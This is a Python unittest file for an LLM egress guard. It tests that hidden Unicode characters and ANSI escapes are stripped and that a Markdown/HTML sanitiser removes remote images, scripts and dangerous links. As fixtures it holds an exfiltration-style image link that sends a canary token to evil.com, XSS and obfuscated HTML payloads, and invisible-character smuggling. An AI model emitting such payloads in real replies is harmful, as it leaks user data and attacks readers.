"""
Category: tests (unittest) for llmguard/canon.py and llmguard/sanitize.py (Drawbridge).

Purpose: Proves the egress canonicaliser strips every hidden-channel kind (ANSI / OSC,
controls, zero-width, bidi, Unicode tags, private use, variation-selector runs, other format
characters), normalises (NFC / NFKC, whitespace, JSON key order, nested "arguments" strings,
tool-call args), reports what it stripped without content, never raises, and that the stream
canonicaliser works line by line across arbitrary chunk boundaries for NDJSON, SSE, escaped
JSON and plain text. TestSanitize proves the Markdown/HTML sanitiser removes remote images,
scripts, event handlers, prefetch links and dangerous URLs, keeps code untouched and honours
the image allowlist.

Where it fits: `python -m unittest discover -s tests` from the project root. Imports
llmguard.canon and llmguard.sanitize only; no network, no files.

Main entry points: TestCanon, TestStream, TestSanitize.

Reads/writes: nothing.

Rules and invariants: pure in-memory tests; every test is deterministic.

Tests: n/a.

Gotchas: string literals use \\u escapes for invisible characters on purpose, so the test
file itself stays readable and survives editors that strip them.
"""
import json
import os
import random
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from llmguard import canon, sanitize  # noqa: E402

CANARY = "CANARY-7f3a9c2b1e-TOKEN"


def kinds(c):
    return {s.kind: s.count for s in c.stripped}


class TestCanon(unittest.TestCase):
    def test_zero_width_split_canary_is_rejoined(self):
        hidden = "\u200b".join(CANARY[i:i + 3] for i in range(0, len(CANARY), 3))
        self.assertNotIn(CANARY, hidden)
        c = canon.canonicalise("token=" + hidden)
        self.assertIn(CANARY, c.text)
        self.assertEqual(kinds(c)["zero-width"], hidden.count("\u200b"))
        self.assertTrue(c.changed)

    def test_each_kind(self):
        cases = {
            "ansi": "a\x1b[31mred\x1b[0m \x1b]8;;https://e.com\x07link\x1b]8;;\x07 \x1b]52;c;aGk=\x07",
            "control": "a\x07b\x00c\x85",
            "zero-width": "a\u200cb\u2060c\ufeffd\u00ad",
            "bidi": "a\u202eb\u2066c\u200f",
            "tag": "a" + "".join(chr(0xE0000 + ord(ch)) for ch in "hi"),
            "private-use": "a\ue000b\U000f0000",
            "variation-run": "a\ufe00\ufe01\ufe02b",
            "format": "a\u206ab\ufff9c",
            "unicode-space": "a\u00a0b\u3000c",
        }
        for kind, text in cases.items():
            with self.subTest(kind=kind):
                c = canon.canonicalise(text, whitespace=False)
                self.assertIn(kind, kinds(c), c)
                for ch in text:
                    if kind not in ("unicode-space",) and ord(ch) > 0x7e:
                        self.assertNotIn(ch, c.text)
                self.assertNotIn("\x1b", c.text)

    def test_ansi_text_survives(self):
        c = canon.canonicalise("\x1b[1mbold\x1b[0m and \x1b]8;;https://x\x07link\x1b]8;;\x07", whitespace=False)
        self.assertEqual(c.text, "bold and link")
        self.assertEqual(kinds(c)["ansi"], 4)

    def test_single_variation_selector_is_benign(self):
        c = canon.canonicalise("I \u2764\ufe0f it")
        self.assertEqual(kinds(c), {"variation-selector": 1})
        self.assertEqual(canon.findings(c.stripped, "x"), [])

    def test_nfc_and_nfkc(self):
        self.assertEqual(canon.canonicalise("e\u0301").text, "\u00e9")
        c = canon.canonicalise("\uff23\uff21\uff2e\uff21\uff32\uff39", form="NFKC")
        self.assertEqual(c.text, "CANARY")
        self.assertEqual(kinds(c)["compatibility"], 6)
        self.assertEqual(canon.canonicalise("\uff23").text, "\uff23")   # NFC leaves fullwidth alone

    def test_whitespace(self):
        c = canon.canonicalise("  a\t\tb   c \r\n\r\n\r\n\r\nd  ")
        self.assertEqual(c.text, "a b c\n\nd")
        self.assertIn("whitespace", kinds(c))
        self.assertEqual(canon.canonicalise("  a\n    b", whitespace=False).text, "  a\n    b")

    def test_json_keys_sorted_and_strings_cleaned(self):
        c = canon.canonicalise('{"b": 1, "a": {"y": "x\\u200by", "x": [1, "z\\u202e"]}}')
        self.assertEqual(c.text, '{"a":{"x":[1,"z"],"y":"xy"},"b":1}')
        self.assertEqual(kinds(c), {"bidi": 1, "zero-width": 1})
        self.assertEqual(canon.canonicalise('{"a":1').text, '{"a":1')     # not JSON: text path

    def test_nested_arguments_string_is_resorted(self):
        msg = {"tool_calls": [{"function": {"name": "f", "arguments": json.dumps({"z": 1, "a": "q\u200b"})}}]}
        c = canon.canonical_json(msg)
        args = json.loads(json.loads(c.text)["tool_calls"][0]["function"]["arguments"])
        self.assertEqual(list(args), ["a", "z"])
        self.assertEqual(args["a"], "q")

    def test_canonical_call_orders_args(self):
        a, s1 = canon.canonical_call({"tool": "http_request", "args": {"url": "u", "body": "b\u200b", "method": "GET"}})
        b, s2 = canon.canonical_call({"args": {"method": "GET", "url": "u", "body": "b"}, "tool": "http_request"})
        self.assertEqual(json.dumps(a), json.dumps(b))
        self.assertEqual(canon.counts(s1), {"zero-width": 1})
        self.assertEqual(s2, [])

    def test_stripped_carries_no_content(self):
        c = canon.canonicalise("secret\u200bvalue" + "".join(chr(0xE0000 + ord(ch)) for ch in "PASSWORD"))
        blob = json.dumps(c.stripped)
        self.assertNotIn("secret", blob)
        self.assertNotIn("PASSWORD", blob)
        self.assertIn("U+200B", blob)

    def test_findings(self):
        c = canon.canonicalise("a\u200bb" + chr(0xE0041) + "\x1b[2J")
        f = {x.check: x.severity for x in canon.findings(c.stripped, "reply")}
        self.assertEqual(f, {"canon.zero-width": "medium", "canon.tag": "high", "canon.ansi": "medium"})
        self.assertEqual(canon.findings(canon.canonicalise("  a  b ").stripped, "x"), [])
        self.assertEqual(canon.summary(c.stripped, canon.INVISIBLE_KINDS), "tag:1, zero-width:1")

    def test_merge(self):
        a = canon.canonicalise("a\u200b").stripped
        b = canon.canonicalise("b\u200b\u200c").stripped
        self.assertEqual(canon.counts(canon.merge(a, b)), {"zero-width": 3})

    def test_never_raises(self):
        rnd = random.Random(7)
        pool = [chr(c) for c in list(range(0, 0x80)) + [0x85, 0x9b, 0x9d, 0x200b, 0x202e, 0xfe0f, 0xe000, 0xd800,
                                                        0xe0041, 0x3000, 0x301]] + ["{", "}", "[", "]", '"', ":"]
        for _ in range(300):
            s = "".join(rnd.choice(pool) for _ in range(rnd.randint(0, 60)))
            c = canon.canonicalise(s)
            self.assertIsInstance(c.text, str)
            canon.canonicalise(s, whitespace=False, json_keys=False, form="NFKC")
        self.assertEqual(canon.canonicalise(None).text, "")
        self.assertEqual(canon.canonicalise(12).text, "12")
        deep = "[" * 5000 + "]" * 5000
        self.assertIsInstance(canon.canonicalise(deep).text, str)


class TestStream(unittest.TestCase):
    def run_stream(self, data: bytes, sizes=(1, 2, 3, 7, 64, 10 ** 6)):
        outs = set()
        for size in sizes:
            sc = canon.StreamCanonicaliser()
            out = b"".join(sc.feed(data[i:i + size]) for i in range(0, len(data), size)) + sc.flush()
            outs.add(out)
        self.assertEqual(len(outs), 1, "output depends on chunking")
        return outs.pop(), sc

    def test_ndjson(self):
        lines = [{"message": {"content": "Hel\u200blo"}}, {"message": {"content": " world"}}, {"done": True}]
        data = b"".join(json.dumps(x).encode() + b"\n" for x in lines)          # ensure_ascii: \u200b escaped
        out, sc = self.run_stream(data)
        got = [json.loads(x) for x in out.splitlines()]
        self.assertEqual(got[0]["message"]["content"], "Hello")
        self.assertEqual(got[1:], lines[1:])
        self.assertEqual(sc.counts, {"zero-width": 1})
        self.assertIn(json.dumps(lines[1]).encode(), out)                       # untouched lines pass byte for byte

    def test_sse(self):
        ev = {"choices": [{"delta": {"content": "a\U000e0041\U000e0042b"}}]}
        data = (b"event: x\ndata: " + json.dumps(ev, ensure_ascii=False).encode() + b"\n\n"
                + b"data: [DONE]\n\n")
        out, sc = self.run_stream(data)
        self.assertIn(b'data: {"choices":[{"delta":{"content":"ab"}}]}\n\n', out)
        self.assertTrue(out.endswith(b"data: [DONE]\n\n"))
        self.assertEqual(sc.counts, {"tag": 2})

    def test_plain_text_and_split_utf8(self):
        data = "caf\u00e9 \u200bok\n\x1b[31mred\x1b[0m\nno newline \u202e end".encode()
        out, sc = self.run_stream(data)
        self.assertEqual(out.decode(), "caf\u00e9 ok\nred\nno newline  end")
        self.assertEqual(sc.counts, {"ansi": 2, "bidi": 1, "zero-width": 1})

    def test_clean_stream_is_identical(self):
        data = b'{"a": 1,  "b": "x"}\r\nplain text\n\n{"c": [1, 2]}'
        out, sc = self.run_stream(data)
        self.assertEqual(out, data)
        self.assertEqual(sc.counts, {})

    def test_long_line_fallback(self):
        sc = canon.StreamCanonicaliser(max_line=16)
        data = ("\u00e9" * 20 + "\u200b" + "x" * 10).encode()
        out = sc.feed(data[:25]) + sc.feed(data[25:]) + sc.flush()
        self.assertEqual(out.decode(), "\u00e9" * 20 + "x" * 10)


class TestSanitize(unittest.TestCase):
    ALLOW = ["img.example.com", "*.cdn.example.org", "https://static.example.net/pub/"]

    def s(self, text, **kw):
        kw.setdefault("image_allowlist", self.ALLOW)
        return sanitize.sanitize_markdown(text, **kw)

    def kinds(self, r):
        return {x.kind for x in r.removed}

    def test_markdown_remote_image_removed(self):
        r = self.s("hi ![chart](https://evil.com/p.png?d=" + CANARY + ") there")
        self.assertEqual(r.text, "hi [image removed: chart] there")
        self.assertEqual(r.removed, [sanitize.Removed("remote-image", "evil.com")])
        self.assertNotIn(CANARY, json.dumps(r.removed))

    def test_allowlist(self):
        for url in ("https://img.example.com/a.png", "https://a.cdn.example.org/x.png",
                    "https://static.example.net/pub/x.png"):
            with self.subTest(url=url):
                self.assertEqual(self.s(f"![x]({url})").text, f"![x]({url})")
        for url in ("https://cdn.example.org/x.png", "https://static.example.net/private/x.png",
                    "https://img.example.com.evil.com/a.png", "//evil.com/x.png", "/local.png",
                    "https://user@img.example.com/a.png", "ftp://img.example.com/a.png", "data:image/png;base64,AAAA"):
            with self.subTest(url=url):
                self.assertIn("[image removed", self.s(f"![x]({url})").text)
        self.assertEqual(self.s("![x](data:image/png;base64,AAAA)", allow_data_images=True).text,
                         "![x](data:image/png;base64,AAAA)")

    def test_reference_image(self):
        r = self.s("![a][r1] and ![b][] and ![c]\n\n[r1]: https://evil.com/1\n[b]: https://img.example.com/b.png\n"
                   "[c]: <https://evil.com/c>")
        self.assertIn("[image removed: a]", r.text)
        self.assertIn("![b][]", r.text)
        self.assertIn("[image removed: c]", r.text)

    def test_html_images_and_obfuscation(self):
        for h in ('<img src="https://evil.com/x.png">', '<IMG SRC="h&#116;tps://evil.com/x.png">',
                  "<img/src=//evil.com/x onerror=alert(1)>", '<img src="https://img.example.com/a" srcset="https://evil.com/2x 2x">',
                  '<picture><source srcset="https://evil.com/a"><img src="https://img.example.com/a"></picture>',
                  '<video poster="https://evil.com/p" src="https://evil.com/v"></video>'):
            with self.subTest(h=h):
                r = self.s(h)
                self.assertNotIn("evil.com", r.text)
                self.assertIn("remote-image", self.kinds(r))
        self.assertEqual(self.s('<img src="https://img.example.com/a.png" alt="ok">').text,
                         '<img src="https://img.example.com/a.png" alt="ok">')

    def test_scripts_handlers_prefetch(self):
        r = self.s('<p onclick="x()" style="background:url(https://evil.com)">hi</p><script>fetch("//e")</script>'
                   '<style>@import url(//e)</style><iframe src="//e"></iframe><svg onload=x><image href=//e /></svg>'
                   '<link rel="prefetch" href="https://evil.com/p"><link rel=dns-prefetch href=//evil.com>'
                   '<meta http-equiv="refresh" content="0;url=https://evil.com"><base href="https://evil.com/">'
                   '<object data="https://evil.com/x"></object><form action="https://evil.com"><input name=q></form>')
        self.assertEqual(r.text, "<p>hi</p>")
        self.assertTrue({"event-handler", "style", "script", "embed", "prefetch", "meta"} <= self.kinds(r), r.removed)

    def test_unclosed_script_drops_rest(self):
        self.assertEqual(self.s("ok <script>alert(1) and more text").text, "ok ")

    def test_links(self):
        r = self.s("[a](javascript:alert(1)) [b](JaVaScRiPt:x) [c](data:text/html,x) [d](https://ok.com/x) "
                   "[e](mailto:a@b.c) [f](#top) <a href=\"java&#x09;script:x\" ping=\"https://e.com\">g</a>")
        self.assertEqual(r.text, "a b c [d](https://ok.com/x) [e](mailto:a@b.c) [f](#top) <a>g</a>")
        self.assertIn("dangerous-url", self.kinds(r))
        inert = self.s("see [docs](https://ok.com/x?q=1)", links="inert").text
        self.assertEqual(inert, "see docs (`https://ok.com/x?q=1`)")
        with self.assertRaises(ValueError):
            self.s("x", links="bogus")

    def test_code_untouched_and_prose_escaped(self):
        text = "```html\n<script>alert(1)</script>\n![x](https://evil.com/a)\n```\nuse `<img src=x>` if a < b\n> quote"
        r = self.s(text)
        self.assertEqual(r.text, "```html\n<script>alert(1)</script>\n![x](https://evil.com/a)\n```\n"
                                 "use `<img src=x>` if a &lt; b\n> quote")
        self.assertEqual(r.removed, [])
        self.assertEqual(self.s("<https://ok.com/auto>").text, "<https://ok.com/auto>")

    def test_half_open_tag_cannot_survive(self):
        for h in ('text <img src="https://evil.com/x" ', "<scr<script>ipt>alert(1)</script>", "<!-- <img src=//e> -->x"):
            with self.subTest(h=h):
                out = self.s(h).text
                self.assertNotIn("<img", out)
                self.assertNotIn("<script", out.lower())

    def test_canonicalise_option_and_findings(self):
        r = self.s("a\u200bb ![x](https://evil.com/q)", canonicalise=True)
        self.assertEqual(r.text, "ab [image removed: x]")
        f = {x.check: x.severity for x in sanitize.findings(r.removed, "reply")}
        self.assertEqual(f, {"canon.zero-width": "medium", "sanitize.remote-image": "medium"})

    def test_never_raises(self):
        rnd = random.Random(11)
        pool = list("<>![]()`\"'=/ &;#\nabcxyz:") + ["<img ", "<script>", "](", "```", "javascript:"]
        for _ in range(300):
            t = "".join(rnd.choice(pool) for _ in range(rnd.randint(0, 40)))
            out = self.s(t).text
            self.assertIsInstance(out, str)
            if "`" not in t:                       # code spans / fences legitimately keep "<script>" as text
                self.assertNotIn("<script", out.lower())


if __name__ == "__main__":
    unittest.main()
